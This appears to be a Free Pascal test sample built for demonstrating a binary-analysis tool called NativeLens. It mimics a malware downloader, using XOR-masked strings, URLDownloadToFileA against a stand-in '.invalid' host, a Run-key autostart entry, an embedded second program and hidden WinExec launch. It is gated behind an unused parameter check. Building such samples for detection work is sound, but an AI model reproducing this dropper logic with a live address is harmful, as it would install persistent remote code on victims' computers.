// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Selahattin Erkoc
program DemoStage1;

// A small program that has the structure of a typical downloader, made for the NativeLens demo (see demo\README.md): texts that are kept masked with one byte,
// an imported download function, an autostart key, a second program inside the file. The branch that would use them never runs (it needs more than three
// command line parameters), and the address is not a real one (".invalid" is reserved for tests). The program is meant to be read by NativeLens, not started.

{$mode delphi}
{$apptype console}

uses
  Windows, SysUtils, StageData;

function URLDownloadToFileA(Caller: Pointer; URL, FileName: PAnsiChar; Reserved: DWORD; Callback: Pointer): HRESULT; stdcall; external 'urlmon.dll' name 'URLDownloadToFileA';

// the masked texts and the masked second program are made by build-sample.py (StageData.pas)
function Unmask(const AData: array of Byte): AnsiString;
var
  I: Integer;
begin
  SetLength(Result, Length(AData));
  for I := 0 to High(AData) do
    Result[I + 1] := AnsiChar(AData[I] xor MaskKey);
end;

procedure RememberStart(const ARunKey, AName, APath: AnsiString);
var
  LKey: HKEY;
begin
  if RegCreateKeyExA(HKEY_CURRENT_USER, PAnsiChar(ARunKey), 0, nil, 0, KEY_SET_VALUE, nil, LKey, nil) = ERROR_SUCCESS then
  begin
    RegSetValueExA(LKey, PAnsiChar(AName), 0, REG_SZ, PAnsiChar(APath), Length(APath) + 1);
    RegCloseKey(LKey);
  end;
end;

var
  LUrl, LRunKey, LName, LTarget: AnsiString;
  LFile: file;
  LPayload: AnsiString;
begin
  if ParamCount > 3 then
  begin
    LUrl := Unmask(MaskedUrl);
    LRunKey := Unmask(MaskedRunKey);
    LName := Unmask(MaskedName);
    LTarget := GetEnvironmentVariable('TEMP') + '\' + LName + '.exe';
    URLDownloadToFileA(nil, PAnsiChar(LUrl), PAnsiChar(LTarget), 0, nil);
    LPayload := Unmask(SecondProgram);
    AssignFile(LFile, LTarget + '.2');
    Rewrite(LFile, 1);
    BlockWrite(LFile, LPayload[1], Length(LPayload));
    CloseFile(LFile);
    RememberStart(LRunKey, LName, LTarget);
    WinExec(PAnsiChar(LTarget), SW_HIDE);
  end;
  WriteLn('demo');
end.
